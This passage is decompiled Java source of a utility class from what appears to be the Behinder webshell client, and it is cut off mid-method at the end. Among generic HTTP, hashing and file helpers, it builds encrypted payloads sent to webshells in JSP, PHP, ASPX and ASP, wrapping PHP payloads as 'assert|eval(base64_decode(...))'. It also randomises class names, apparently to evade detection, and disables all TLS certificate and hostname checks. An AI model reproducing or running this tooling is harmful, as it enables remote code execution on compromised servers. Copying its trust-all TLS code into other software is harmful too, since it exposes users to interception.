/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.utils;

import java.awt.Desktop;
import java.awt.Toolkit;
import java.awt.datatransfer.Clipboard;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;
import java.awt.datatransfer.Transferable;
import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.UncheckedIOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.MalformedURLException;
import java.net.Proxy;
import java.net.Socket;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.net.URLDecoder;
import java.net.UnknownHostException;
import java.security.KeyManagementException;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.security.SecureRandom;
import java.security.cert.X509Certificate;
import java.sql.Timestamp;
import java.text.NumberFormat;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Date;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Collector;
import java.util.zip.GZIPInputStream;
import javafx.scene.control.Alert;
import javafx.scene.control.ButtonType;
import javafx.scene.control.Label;
import javafx.scene.control.TextField;
import javafx.scene.image.Image;
import javafx.scene.layout.GridPane;
import javafx.stage.Stage;
import javafx.stage.Window;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import javax.tools.FileObject;
import javax.tools.ForwardingJavaFileManager;
import javax.tools.JavaCompiler;
import javax.tools.JavaFileManager;
import javax.tools.JavaFileObject;
import javax.tools.SimpleJavaFileObject;
import javax.tools.ToolProvider;
import net.rebeyond.behinder.core.Constants;
import net.rebeyond.behinder.core.Crypt;
import net.rebeyond.behinder.core.ICrypt;
import net.rebeyond.behinder.core.Params;
import net.rebeyond.behinder.entity.TransProtocol;
import net.rebeyond.behinder.ui.controller.MainController;
import net.rebeyond.behinder.utils.CipherUtils;
import net.rebeyond.behinder.utils.OKHttpClientUtil;
import net.rebeyond.behinder.utils.jc.Run;
import org.json.JSONArray;
import org.json.JSONObject;

public class Utils {
    private static Map<String, JavaFileObject> fileObjects = new ConcurrentHashMap<String, JavaFileObject>();
    public static Map<Alert.AlertType, Alert> alertMap = new HashMap<Alert.AlertType, Alert>();

    public static Alert getAlert(Alert.AlertType type) {
        Alert alert = alertMap.get((Object)type);
        if (alert == null) {
            alert = new Alert(type);
            Stage stage = (Stage)alert.getDialogPane().getScene().getWindow();
            try {
                stage.getIcons().add(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/logo.jpg"))));
            } catch (Exception exception) {
                // empty catch block
            }
            alert.setResizable(true);
            alert.setHeaderText("");
            Window window = alert.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e -> window.hide());
            alertMap.put(type, alert);
        }
        return alert;
    }

    public static boolean checkIP(String ipAddress) {
        String ip = "([1-9]|[1-9]\\d|1\\d{2}|2[0-4]\\d|25[0-5])(\\.(\\d|[1-9]\\d|1\\d{2}|2[0-4]\\d|25[0-5])){3}";
        Pattern pattern = Pattern.compile(ip);
        Matcher matcher = pattern.matcher(ipAddress);
        return matcher.matches();
    }

    public static boolean checkPort(String portTxt) {
        String port = "([0-9]{1,5})";
        Pattern pattern = Pattern.compile(port);
        Matcher matcher = pattern.matcher(portTxt);
        return matcher.matches() && Integer.parseInt(portTxt) >= 1 && Integer.parseInt(portTxt) <= 65535;
    }

    public static String getKey(String password) throws Exception {
        return Utils.getMD5(password);
    }

    public static String sendPostRequest(String urlPath, String cookie, String data) throws Exception {
        StringBuilder result = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection)url.openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data.getBytes());
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            String line;
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while ((line = reader.readLine()) != null) {
                result = result.append(line + "\n");
            }
        }
        return result.toString();
    }

    public static Map<String, Object> requestAndParse(String urlPath, Map<String, String> header, byte[] data, int compareMode, int beginIndex, int endIndex, byte[] prefixBytes, byte[] suffixBytes) throws Exception {
        Map<String, Object> resultObj = Utils.sendPostRequestBinary(urlPath, header, data);
        byte[] resData = (byte[])resultObj.get("data");
        resultObj.put("data", resData);
        return resultObj;
    }

    private static void addToolsLib(URL jarPath) throws Exception {
        Method method = URLClassLoader.class.getDeclaredMethod("addURL", URL.class);
        method.setAccessible(true);
        URLClassLoader classLoader = (URLClassLoader)ClassLoader.getSystemClassLoader();
        method.invoke(classLoader, jarPath);
        method.setAccessible(false);
    }

    private static JavaCompiler getCompilerInner() throws Exception {
        Class<?> JavacTool2 = Class.forName("com.sun.tools.javac.api.JavacTool");
        JavaCompiler javaCompiler = (JavaCompiler)JavacTool2.newInstance();
        return javaCompiler;
    }

    public static JavaCompiler getCompiler() throws Exception {
        JavaCompiler javaCompiler = ToolProvider.getSystemJavaCompiler();
        if (javaCompiler != null) {
            return javaCompiler;
        }
        throw new Exception("\u672c\u5730\u673a\u5668\u4e0a\u6ca1\u6709\u627e\u5230\u7f16\u8bd1\u73af\u5883\uff0c\u4e3a\u4e86\u6b63\u5e38\u4f7f\u7528\u81ea\u5b9a\u4e49\u4f20\u8f93\u534f\u8bae\u529f\u80fd\uff0c\u8bf7\u4f7f\u7528JDK\uff08\u800c\u975eJRE\uff09\u73af\u5883\u6253\u5f00\u672c\u8f6f\u4ef6.");
    }

    public static Map<String, Object> sendPostRequestBinary(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        return OKHttpClientUtil.post(urlPath, header, data);
    }

    public static Map<String, Object> sendPostRequestBinaryOld(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        HttpURLConnection conn;
        HashMap<String, Object> result = new HashMap<String, Object>();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        URL url = new URL(urlPath);
        if (MainController.currentProxy.get("proxy") != null) {
            Proxy proxy = (Proxy)MainController.currentProxy.get("proxy");
            conn = (HttpURLConnection)url.openConnection(proxy);
        } else {
            conn = (HttpURLConnection)url.openConnection();
        }
        conn.setConnectTimeout(15000);
        conn.setUseCaches(false);
        conn.setRequestMethod("POST");
        if (header != null) {
            Object[] keys2 = header.keySet().toArray();
            Arrays.sort(keys2);
            for (Object key : keys2) {
                conn.setRequestProperty(key.toString(), header.get(key));
            }
        }
        conn.setRequestProperty("Pragma", null);
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            byte[] buffer;
            DataInputStream din;
            String encoding = conn.getContentEncoding();
            if (encoding != null) {
                if (encoding != null && encoding.equals("gzip")) {
                    GZIPInputStream gZIPInputStream = null;
                    gZIPInputStream = new GZIPInputStream(conn.getInputStream());
                    DataInputStream din2 = new DataInputStream(gZIPInputStream);
                    byte[] buffer2 = new byte[1024];
                    int length = 0;
                    while ((length = din2.read(buffer2)) != -1) {
                        bos.write(buffer2, 0, length);
                    }
                } else {
                    din = new DataInputStream(conn.getInputStream());
                    buffer = new byte[1024];
                    int length = 0;
                    while ((length = din.read(buffer)) != -1) {
                        bos.write(buffer, 0, length);
                    }
                }
            } else {
                din = new DataInputStream(conn.getInputStream());
                buffer = new byte[1024];
                int length = 0;
                while ((length = din.read(buffer)) != -1) {
                    bos.write(buffer, 0, length);
                }
            }
        } else {
            DataInputStream din = new DataInputStream(conn.getErrorStream());
            byte[] buffer = new byte[1024];
            int length = 0;
            while ((length = din.read(buffer)) != -1) {
                bos.write(buffer, 0, length);
            }
            throw new Exception(new String(bos.toByteArray(), "GBK"));
        }
        byte[] resData = bos.toByteArray();
        result.put("data", resData);
        HashMap<String, String> responseHeader = new HashMap<String, String>();
        for (String key : conn.getHeaderFields().keySet()) {
            responseHeader.put(key, conn.getHeaderField(key));
        }
        responseHeader.put("status", conn.getResponseCode() + "");
        result.put("header", responseHeader);
        return result;
    }

    public static String sendPostRequest(String urlPath, String cookie, byte[] data) throws Exception {
        StringBuilder sb = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection)url.openConnection();
        conn.setRequestProperty("Content-Type", "application/octet-stream");
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            String line;
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while ((line = reader.readLine()) != null) {
                sb = sb.append(line + "\n");
            }
        } else {
            String line;
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getErrorStream(), "UTF-8"));
            while ((line = reader.readLine()) != null) {
                sb = sb.append(line + "\n");
            }
            throw new Exception("\u8bf7\u6c42\u8fd4\u56de\u5f02\u5e38" + sb.toString());
        }
        String result = sb.toString();
        if (result.endsWith("\n")) {
            result = result.substring(0, result.length() - 1);
        }
        return result;
    }

    public static byte[] shortToBytes(int n) {
        byte[] b = new byte[2];
        b[1] = (byte)(n & 0xFF);
        b[0] = (byte)(n >> 8 & 0xFF);
        return b;
    }

    public static byte[] intToBytes(int n) {
        byte[] b = new byte[4];
        b[3] = (byte)(n & 0xFF);
        b[2] = (byte)(n >> 8 & 0xFF);
        b[1] = (byte)(n >> 16 & 0xFF);
        b[0] = (byte)(n >> 24 & 0xFF);
        return b;
    }

    public static String sendGetRequest(String urlPath, String cookie) throws Exception {
        StringBuilder sb = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection)url.openConnection();
        conn.setRequestProperty("Content-Type", "text/plain");
        conn.setRequestMethod("GET");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        if (conn.getResponseCode() == 200) {
            String line;
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while ((line = reader.readLine()) != null) {
                sb = sb.append(line + "\n");
            }
        } else {
            String line;
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getErrorStream(), "UTF-8"));
            while ((line = reader.readLine()) != null) {
                sb = sb.append(line + "\n");
            }
            throw new Exception("\u8bf7\u6c42\u8fd4\u56de\u5f02\u5e38" + sb.toString());
        }
        String result = sb.toString();
        if (result.endsWith("\n")) {
            result = result.substring(0, result.length() - 1);
        }
        return result;
    }

    public static boolean openWebpage(URI uri) {
        Desktop desktop;
        Desktop desktop2 = desktop = Desktop.isDesktopSupported() ? Desktop.getDesktop() : null;
        if (desktop != null && desktop.isSupported(Desktop.Action.BROWSE)) {
            try {
                desktop.browse(uri);
                return true;
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        return false;
    }

    public static byte[] getEvalDataWithTransprotocol(ICrypt cryptor, String key, String type, byte[] payload) throws Exception {
        TransProtocol transProtocol = cryptor.getTransProtocol(type);
        HashMap<String, String> params = new HashMap<String, String>();
        byte[] bincls = new byte[]{};
        if (type.equals("jsp")) {
            bincls = Params.getParamedClass("Eval", params, transProtocol);
        } else if (type.equals("asp")) {
            bincls = new String(bincls).replace("__Encrypt__", transProtocol.getEncode()).getBytes();
        } else if (type.equals("php")) {
            bincls = (new String(bincls) + "\n" + transProtocol.getEncode() + "\n").getBytes();
        } else if (type.equals("aspx")) {
            // empty if block
        }
        return Utils.getEvalData(cryptor, type, bincls);
    }

    public static byte[] getEvalData(ICrypt cryptor, String type, byte[] payload) throws Exception {
        byte[] result = null;
        if (type.equals("jsp")) {
            result = cryptor.encrypt(payload);
        } else if (type.equals("php")) {
            if (!cryptor.isCustomized()) {
                payload = ("assert|eval(base64_decode('" + Base64.getEncoder().encodeToString(payload) + "'));").getBytes();
            }
            result = cryptor.encrypt(payload);
        } else if (type.equals("aspx")) {
            LinkedHashMap<String, String> params = new LinkedHashMap<String, String>();
            params.put("code", new String(payload));
            result = Utils.getData(cryptor, "Eval", params, type);
        } else if (type.equals("asp")) {
            result = cryptor.encrypt(payload);
        }
        return result;
    }

    public static String bytesToHex(byte[] bytes) {
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < bytes.length; ++i) {
            String hex = Integer.toHexString(bytes[i] & 0xFF);
            if (hex.length() < 2) {
                sb.append(0);
            }
            sb.append(hex);
        }
        return sb.toString();
    }

    public static byte hexToByte(String inHex) {
        return (byte)Integer.parseInt(inHex, 16);
    }

    public static byte[] hexToByteArray(String inHex) {
        byte[] result;
        int hexlen = inHex.length();
        if (hexlen % 2 == 1) {
            result = new byte[++hexlen / 2];
            inHex = "0" + inHex;
        } else {
            result = new byte[hexlen / 2];
        }
        int j = 0;
        for (int i = 0; i < hexlen; i += 2) {
            result[j] = Utils.hexToByte(inHex.substring(i, i + 2));
            ++j;
        }
        return result;
    }

    public static byte[] getPluginData(String key, String payloadPath, Map<String, String> params, String type) throws Exception {
        if (type.equals("jsp")) {
            byte[] bincls = Params.getParamedClassForPlugin(payloadPath, params);
            return bincls;
        }
        if (type.equals("php")) {
            byte[] bincls = Params.getParamedPhpForPlugin(payloadPath, params);
            return bincls;
        }
        if (type.equals("aspx")) {
            byte[] bincls = Params.getParamedAssemblyForPlugin(payloadPath, params);
            return bincls;
        }
        if (type.equals("asp")) {
            byte[] bincls = Params.getParamedAsp(payloadPath, params);
            byte[] encrypedBincls = Crypt.EncryptForAsp(bincls, key);
            return encrypedBincls;
        }
        return null;
    }

    public static byte[] getData(String key, int encryptType, String className, Map<String, String> params, String type) throws Exception {
        return Utils.getData(key, encryptType, className, params, type, null);
    }

    public static String map2Str(Map<String, String> paramsMap) {
        String result = "";
        for (String key : paramsMap.keySet()) {
            result = result + key + "^" + paramsMap.get(key) + "\n";
        }
        return result;
    }

    public static String getFileType(String fileName) {
        int extIndex = fileName.lastIndexOf(".");
        return extIndex >= 0 ? fileName.substring(extIndex + 1).toLowerCase() : "";
    }

    public static String getRandomClassName(String sourceName) {
        String randomName;
        String[] domainAs = new String[]{"com", "net", "org", "sun"};
        String domainB = Utils.getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String domainC = Utils.getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String domainD = Utils.getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String className = Utils.getRandomAlpha(new Random().nextInt(7) + 4);
        className = className.substring(0, 1).toUpperCase() + className.substring(1).toLowerCase();
        int domainAIndex = new Random().nextInt(4);
        String domainA = domainAs[domainAIndex];
        int randomSegments = new Random().nextInt(3) + 3;
        switch (randomSegments) {
            case 3: {
                randomName = domainA + "/" + domainB + "/" + className;
                break;
            }
            case 4: {
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + className;
                break;
            }
            case 5: {
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + domainD + "/" + className;
                break;
            }
            default: {
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + domainD + "/" + className;
            }
        }
        while (randomName.length() > sourceName.length()) {
        }
        return randomName;
    }

    public static byte[] getData(ICrypt cryptor, String className, Map<String, String> params, String scriptType, byte[] extraData) throws Exception {
        if (scriptType.equals("jsp")) {
            byte[] bincls = Params.getParamedClass(className, params, cryptor.getTransProtocol(scriptType));
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = cryptor.encrypt(bincls);
            return encrypedBincls;
        }
        if (scriptType.equals("php")) {
            byte[] bincls = Params.getParamedPhp(className, params, cryptor.getTransProtocol(scriptType));
            if (!cryptor.isCustomized()) {
                bincls = ("assert|eval(base64_decode('" + Base64.getEncoder().encodeToString(bincls) + "'));").getBytes();
            }
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = cryptor.encrypt(bincls);
            return encrypedBincls;
        }
        if (scriptType.equals("aspx")) {
            byte[] bincls = Params.getParamedAssembly(className, params, cryptor.getTransProtocol(scriptType));
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = cryptor.encrypt(bincls);
            return encrypedBincls;
        }
        if (scriptType.equals("asp")) {
            byte[] bincls = Params.getParamedAsp(className, params, cryptor.getTransProtocol(scriptType));
            byte[] encrypedBincls = cryptor.encrypt(bincls);
            return encrypedBincls;
        }
        if (scriptType.equals("native")) {
            JSONObject payloadObj = new JSONObject();
            String shellAction = Utils.getShellAction(5);
            if (shellAction.equals("parseCommonAction")) {
                shellAction = Utils.getShellAction(6);
            }
            payloadObj.put("action", shellAction);
            JSONArray paramArr = new JSONArray();
            for (String paramName : params.keySet()) {
                JSONObject paramObj = new JSONObject();
                paramObj.put("name", paramName);
                paramObj.put("value", params.get(paramName));
                paramArr.put(paramObj);
            }
            payloadObj.put("params", paramArr);
            byte[] encrypedBincls = cryptor.encryptCompatible(payloadObj.toString().getBytes());
            return encrypedBincls;
        }
        return null;
    }

    public static byte[] getData(ICrypt cryptor, String className, Map<String, String> params, String scriptType) throws Exception {
        return Utils.getData(cryptor, className, params, scriptType, null);
    }

    public static byte[] getData(String key, int encryptType, String className, Map<String, String> params, String type, byte[] extraData) throws Exception {
        if (type.equals("jsp")) {
            byte[] bincls = Params.getParamedClass(className, params);
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = Crypt.Encrypt(bincls, key);
            String basedEncryBincls = Base64.getEncoder().encodeToString(encrypedBincls);
            return basedEncryBincls.getBytes();
        }
        if (type.equals("php")) {
            byte[] bincls = Params.getParamedPhp(className, params);
            bincls = Base64.getEncoder().encodeToString(bincls).getBytes();
            bincls = ("assert|eval(base64_decode('" + new String(bincls) + "'));").getBytes();
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = Crypt.EncryptForPhp(bincls, key, encryptType);
            return ("\n" + Base64.getEncoder().encodeToString(encrypedBincls)).getBytes();
        }
        if (type.equals("aspx")) {
            byte[] bincls = Params.getParamedAssembly(className, params);
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = Crypt.EncryptForCSharp(bincls, key);
            return encrypedBincls;
        }
        if (type.equals("asp")) {
            byte[] bincls = Params.getParamedAsp(className, params);
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encrypedBincls = Crypt.EncryptForAsp(bincls, key);
            return encrypedBincls;
        }
        if (type.equals("native")) {
            JSONObject payloadObj = new JSONObject();
            String shellAction = Utils.getShellAction(5);
            payloadObj.put("action", shellAction);
            JSONArray paramArr = new JSONArray();
            for (String paramName : params.keySet()) {
                JSONObject paramObj = new JSONObject();
                paramObj.put("name", paramName);
                paramObj.put("value", params.get(paramName));
                paramArr.put(paramObj);
            }
            payloadObj.put("params", paramArr);
            byte[] encrypedBincls = Crypt.Encrypt(payloadObj.toString().getBytes(), key);
            String basedEncryBincls = Base64.getEncoder().encodeToString(encrypedBincls);
            return (basedEncryBincls + "\n").getBytes();
        }
        return null;
    }

    public static String getShellAction(int depth) {
        return Utils.getMethodName(depth);
    }

    public static String getMethodName(int depth) {
        StackTraceElement[] ste = Thread.currentThread().getStackTrace();
        return ste[depth].getMethodName();
    }

    public static byte[] getFileData(String filePath) throws Exception {
        byte[] fileContent = new byte[]{};
        FileInputStream fis = new FileInputStream(new File(filePath));
        byte[] buffer = new byte[10240000];
        int length = 0;
        while ((length = fis.read(buffer)) > 0) {
            fileContent = Utils.mergeBytes(fileContent, Arrays.copyOfRange(buffer, 0, length));
        }
        fis.close();
        return fileContent;
    }

    public static void writeFileData(String filePath, byte[] fileContent) throws Exception {
        FileOutputStream fso = new FileOutputStream(filePath);
        fso.write(fileContent);
        fso.flush();
        fso.close();
    }

    public static List<byte[]> splitBytes(byte[] content, int size) throws Exception {
        ArrayList<byte[]> result = new ArrayList<byte[]>();
        byte[] buffer = new byte[size];
        ByteArrayInputStream bis = new ByteArrayInputStream(content);
        int length = 0;
        while ((length = bis.read(buffer)) > 0) {
            result.add(Arrays.copyOfRange(buffer, 0, length));
        }
        bis.close();
        return result;
    }

    public static int indexOf(byte[] outerArray, byte[] smallerArray) {
        for (int i = 0; i < outerArray.length - smallerArray.length + 1; ++i) {
            boolean found = true;
            for (int j = 0; j < smallerArray.length; ++j) {
                if (outerArray[i + j] == smallerArray[j]) continue;
                found = false;
                break;
            }
            if (!found) continue;
            return i;
        }
        return -1;
    }

    public static String[] splitString(String str, int length) {
        int len = str.length();
        String[] arr = new String[(len + length - 1) / length];
        for (int i = 0; i < len; i += length) {
            int n = len - i;
            if (n > length) {
                n = length;
            }
            arr[i / length] = str.substring(i, i + n);
        }
        return arr;
    }

    public static void setClipboardString(String text) {
        Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
        StringSelection trans = new StringSelection(text);
        clipboard.setContents(trans, null);
    }

    public static String getClipboardString() {
        String result = "";
        Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
        Transferable trnas = clipboard.getContents(null);
        if (trnas != null && trnas.isDataFlavorSupported(DataFlavor.stringFlavor)) {
            try {
                result = (String)trnas.getTransferData(DataFlavor.stringFlavor);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        return result;
    }

    public static byte[] getResourceData(String filePath) throws Exception {
        InputStream is = Utils.class.getClassLoader().getResourceAsStream(filePath);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buffer = new byte[102400];
        int num = 0;
        while ((num = is.read(buffer)) != -1) {
            bos.write(buffer, 0, num);
            bos.flush();
        }
        is.close();
        return bos.toByteArray();
    }

    public static byte[] ascii2unicode(String str, int type) throws Exception {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(buf);
        for (byte b : str.getBytes()) {
            out.writeByte(b);
            out.writeByte(0);
        }
        if (type == 1) {
            out.writeChar(0);
        }
        return buf.toByteArray();
    }

    public static byte[] mergeBytes(byte[] a, byte[] b) throws Exception {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        output.write(a);
        output.write(b);
        return output.toByteArray();
    }

    public static JSONObject entity2jsonObject(Object entity) {
        JSONObject jsonObject = new JSONObject();
        for (Field field : entity.getClass().getDeclaredFields()) {
            try {
                String name = field.getName();
                String value = field.get(entity).toString();
                jsonObject.put(name, value);
            } catch (IllegalAccessException e) {
                e.printStackTrace();
            }
        }
        return jsonObject;
    }

    public static String getPercent(int small, int big) {
        NumberFormat numberFormat = NumberFormat.getInstance();
        numberFormat.setMaximumFractionDigits(2);
        String result = numberFormat.format((float)small / (float)big * 100.0f) + "%";
        return result;
    }

    public static byte[] getClassFromSourceCode(String sourceCode) throws Exception {
        return Run.getClassFromSourceCode(sourceCode);
    }

    public static String getSelfPath() throws Exception {
        String currentPath = Utils.class.getProtectionDomain().getCodeSource().getLocation().getPath();
        currentPath = currentPath.substring(0, currentPath.lastIndexOf("/") + 1);
        currentPath = new File(currentPath).getCanonicalPath();
        return currentPath;
    }

    public static String getSelfPath(String coding) throws Exception {
        return URLDecoder.decode(Utils.getSelfPath(), coding);
    }

    public static String getSelfJarPath() throws Exception {
        String currentPath = Utils.class.getProtectionDomain().getCodeSource().getLocation().getPath().toString();
        if (System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0 && currentPath.startsWith("/")) {
            currentPath = currentPath.substring(1);
        }
        return currentPath;
    }

    public static <T> T json2Obj(JSONObject json, Class target) throws Exception {
        Object obj = target.newInstance();
        for (Field f : target.getDeclaredFields()) {
            try {
                String filedName = f.getName();
                String setName = "set" + filedName.substring(0, 1).toUpperCase() + filedName.substring(1);
                Method m = target.getMethod(setName, String.class);
                m.invoke(obj, json.get(filedName).toString());
            } catch (Exception e) {
                // empty catch block
            }
        }
        return obj;
    }

    public static String getMD5(String input) throws NoSuchAlgorithmException {
        if (input == null || input.length() == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance("MD5");
        md5.update(input.getBytes());
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", b));
        }
        return sb.toString().substring(0, 16);
    }

    public static String getMD5(byte[] input) throws NoSuchAlgorithmException {
        if (input == null || input.length == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance("MD5");
        md5.update(input);
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", b));
        }
        return sb.toString().substring(0, 16);
    }

    public static String getFileMD5(String filePath) throws Exception {
        byte[] input = Utils.getFileData(filePath);
        if (input == null || input.length == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance("MD5");
        md5.update(input);
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", b));
        }
        return sb.substring(0, 16);
    }

    public static void main(String[] args2) {
        String sourceCode = "package net.rebeyond.behinder.utils;public class Hello{    public String sayHello (String name) {return \"Hello,\" + name + \"!\";}}";
        try {
            Utils.getClassFromSourceCode(sourceCode);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static void disableSslVerification() {
        try {
            TrustManager[] trustAllCerts = new TrustManager[]{new X509TrustManager(){

                @Override
                public X509Certificate[] getAcceptedIssuers() {
                    return null;
                }

                @Override
                public void checkClientTrusted(X509Certificate[] certs, String authType) {
                }

                @Override
                public void checkServerTrusted(X509Certificate[] certs, String authType) {
                }
            }};
            SSLContext sc = SSLContext.getInstance("SSL");
            sc.init(null, trustAllCerts, new SecureRandom());
            ArrayList<String> cipherSuites = new ArrayList<String>();
            for (String cipher : sc.getSupportedSSLParameters().getCipherSuites()) {
                if (cipher.indexOf("_DHE_") >= 0 || cipher.indexOf("_DH_") >= 0) continue;
                cipherSuites.add(cipher);
            }
            HttpsURLConnection.setDefaultSSLSocketFactory(new MySSLSocketFactory(sc.getSocketFactory(), cipherSuites.toArray(new String[0])));
            HostnameVerifier allHostsValid = new HostnameVerifier(){

                @Override
                public boolean verify(String hostname, SSLSession session) {
                    return true;
                }
            };
            HttpsURLConnection.setDefaultHostnameVerifier(allHostsValid);
        } catch (NoSuchAlgorithmException e) {
            e.printStackTrace();
        } catch (KeyManagementException e) {
            e.printStackTrace();
        }
    }

    public static Map<String, String> jsonToMap(JSONObject obj) {
        HashMap<String, String> result = new HashMap<String, String>();
        for (String key : obj.keySet()) {
            result.put(key, (String)obj.get(key));
        }
        return result;
    }

    public static Timestamp getCurrentDate() {
        return new Timestamp(System.currentTimeMillis());
    }

    public static Timestamp stringToTimestamp(String timeString) {
        Timestamp timestamp = null;
        try {
            SimpleDateFormat dateFormat = new SimpleDateFormat("yyyy-MM-dd hh:mm:ss.SSS");
            Date parsedDate = dateFormat.parse(timeString);
            timestamp = new Timestamp(parsedDate.getTime());
        } catch (Exception exception) {
            // empty catch block
        }
        return timestamp;
    }

    public static String getRandomString(int length) {
        String str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        Random random = new Random();
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < length; ++i) {
            int number = random.nextInt(62);
            sb.append(str.charAt(number));
        }
        return sb.toString();
    }

    public static String getRandomAlpha(int length) {
        String str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        Random random = new Random();
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < length; ++i) {
            int number = random.nextInt(52);
            sb.append(str.charAt(number));
        }
        return sb.toString();
    }

    public static String getWhatever() {
        int randStringLength = new SecureRandom().nextInt(3000);
        String randString = Utils.getRandomString(randStringLength);
        return randString;
    }

    public static int matchData(byte[] srcData, byte[] dataToFind) {
        int iDataLen = srcData.length;
        int iDataToFindLen = dataToFind.length;
        boolean bGotData = false;
        int iMatchDataCntr = 0;
        for (int i = 0; i < iDataLen; ++i) {
            if (srcData[i] == dataToFind[iMatchDataCntr]) {
                ++iMatchDataCntr;
                bGotData = true;
            } else if (srcData[i] == dataToFind[0]) {
                iMatchDataCntr = 1;
            } else {
                iMatchDataCntr = 0;
                bGotData = false;
            }
            if (iMatchDataCntr != iDataToFindLen) continue;
            return i - dataToFind.length + 1;
        }
        return -1;
    }

    public static String formatPath(String path) {
        if (path.indexOf("\\") > 0) {
            path = path.replaceAll("\\\\", "/");
        }
        if (path.endsWith(":")) {
            path = path + "/";
